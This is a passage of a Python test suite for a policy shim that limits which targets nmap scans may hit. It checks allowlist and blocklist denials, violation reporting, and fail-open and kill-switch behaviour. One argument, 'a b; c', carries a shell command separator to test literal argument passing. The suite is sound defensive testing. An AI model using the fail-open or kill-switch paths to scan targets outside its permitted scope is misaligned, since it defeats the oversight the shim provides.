        return subprocess.run([sys.executable, link or self.link] + args, capture_output=True, text=True,
                              env=self.env(path), timeout=30)

    def ran_with(self, result, args):
        return result.returncode == 0 and result.stdout == "".join(f"ARG:{a}\n" for a in args)

    ALLOW = {"mode": "allowlist", "allow": ["scanme.example"], "block": [], "allow_private": False,
             "enforcement": "tools", "report_violations": True, "note": "", "invalid": []}

    def test_an_allowed_command_runs_the_real_tool_with_identical_arguments(self):
        self.write_policy(self.ALLOW)
        args = ["-sV", "-p", "1-1000", "--script-args", "a b; c", "scanme.example"]
        result = self.run_shim(args)
        self.assertTrue(self.ran_with(result, args), result)

    def test_the_link_runs_directly_through_its_shebang(self):
        if not os.access(self.scope, os.X_OK):
            self.skipTest("the scope script is not executable in this checkout")
        self.write_policy(self.ALLOW)
        result = subprocess.run([self.link, "scanme.example"], capture_output=True, text=True,
                                env=self.env(), timeout=30)
        self.assertTrue(self.ran_with(result, ["scanme.example"]), result)

    def test_a_denied_command_exits_126_without_running_the_tool(self):
        self.write_policy(self.ALLOW)
        result = self.run_shim(["-sV", "evil.example"])
        self.assertEqual(result.returncode, 126)
        self.assertEqual(result.stdout, "")
        self.assertEqual(result.stderr.splitlines(), [
            "spectranox: blocked by license policy: evil.example is not in the list of targets your license permits",
            "See what is permitted: spectranox-scope status"])

    def test_a_denial_hands_one_violation_line_to_the_daemon(self):
        self.write_policy(self.ALLOW)
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        server.bind(os.path.join(self.run_dir, "control.sock"))
        server.listen(1)
        server.settimeout(10)
        received = []

        def serve():
            try:
                conn, _ = server.accept()
                with conn:
                    conn.settimeout(5)
                    data = b""
                    while not data.endswith(b"\n"):
                        chunk = conn.recv(4096)
                        if not chunk:
                            break
                        data += chunk
                    received.append(data)
            except OSError:
                pass

        worker = threading.Thread(target=serve)
        worker.start()
        try:
            result = self.run_shim(["evil.example"])
        finally:
            worker.join(10)
            server.close()
        self.assertEqual(result.returncode, 126)
        self.assertEqual(len(received), 1)
        message = json.loads(received[0].decode())
        self.assertEqual(message, {"op": "telemetry.violation",
                                   "args": {"tool": "nmap", "target": "evil.example", "rule": None,
                                            "mode": "allowlist"}})

    def test_a_denial_without_a_daemon_still_exits_126_quickly(self):
        self.write_policy({"mode": "blocklist", "block": ["*.gov"], "enforcement": "tools"})
        result = self.run_shim(["www.agency.gov"])
        self.assertEqual(result.returncode, 126)
        self.assertIn("(rule: *.gov)", result.stderr)

    def test_a_corrupt_state_file_fails_open(self):
        with open(self.state, "w") as handle:
            handle.write("{not json")
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_a_missing_state_file_fails_open(self):
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_an_open_policy_runs_the_tool_without_loading_the_policy_module(self):
        # A module beside the link that would exit 99 on import proves the fast path skips it.
        with open(os.path.join(self.shim_dir, "spectranox_policy.py"), "w") as handle:
            handle.write("import os\nos._exit(99)\n")
        self.write_policy({"mode": "open", "block": [], "enforcement": "tools"})
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_enforcement_ai_leaves_the_tools_alone(self):
        self.write_policy(dict(self.ALLOW, enforcement="ai"))
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_the_kill_switch_runs_the_tool_even_when_the_policy_denies(self):
        self.write_policy(self.ALLOW)
        open(self.off, "w").close()
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_a_broken_policy_module_fails_open(self):
        # The loading helper looks beside the path the shim was run as first, so a broken module
        # next to the link is the one that gets loaded.
        with open(os.path.join(self.shim_dir, "spectranox_policy.py"), "w") as handle:
            handle.write("raise RuntimeError('broken on purpose')\n")
        self.write_policy(self.ALLOW)
        self.assertTrue(self.ran_with(self.run_shim(["evil.example"]), ["evil.example"]))

    def test_a_missing_real_tool_exits_127(self):
        name = "spectranox-no-such-tool-4711"
        link = os.path.join(self.shim_dir, name)
        os.symlink(self.scope, link)
        self.write_policy(self.ALLOW)
        result = self.run_shim(["x"], link=link, path=self.shim_dir)
        self.assertEqual(result.returncode, 127)
        self.assertEqual(result.stderr.strip(), f"{name}: command not found")

    def test_the_shim_skips_other_links_to_itself_on_the_path(self):
        second = os.path.join(self.tmp, "second")
        os.makedirs(second)
        os.symlink(self.scope, os.path.join(second, "nmap"))
        self.write_policy(self.ALLOW)
        path = os.pathsep.join([self.shim_dir, second, self.real_dir])
        self.assertTrue(self.ran_with(self.run_shim(["scanme.example"], path=path), ["scanme.example"]))

    def run_scope(self, args):
        return subprocess.run([sys.executable, self.scope] + args, capture_output=True, text=True,
                              env=self.env(), timeout=30)

    def test_check_prints_one_line_per_target_and_exits_3_when_any_is_blocked(self):
        self.write_policy(self.ALLOW)
        result = self.run_scope(["check", "scanme.example", "evil.example"])
        self.assertEqual(result.returncode, 3)
        lines = result.stdout.splitlines()
        self.assertTrue(lines[0].startswith("allowed  scanme.example  "))
        self.assertEqual(lines[1], "blocked  evil.example  evil.example is not in the list of targets your license permits")
        self.assertEqual(self.run_scope(["check", "scanme.example"]).returncode, 0)

    def test_status_shows_mode_enforcement_and_rules(self):
        self.write_policy(dict(self.ALLOW, note="Scan only the client site."))
        result = self.run_scope(["status"])
        self.assertEqual(result.returncode, 0)
        for text in ("mode: allowlist", "enforcement: tools", "allow rules: 1", "scanme.example",
                     "message from your license: Scan only the client site."):
            self.assertIn(text, result.stdout)

    def test_exec_checks_then_runs_or_refuses(self):
        self.write_policy(self.ALLOW)
        allowed = self.run_scope(["exec", "nmap", "-Pn", "scanme.example"])
        self.assertTrue(self.ran_with(allowed, ["-Pn", "scanme.example"]), allowed)
        denied = self.run_scope(["exec", "nmap", "evil.example"])
        self.assertEqual(denied.returncode, 126)
        self.assertEqual(denied.stdout, "")


if __name__ == "__main__":
    unittest.main(verbosity=2)
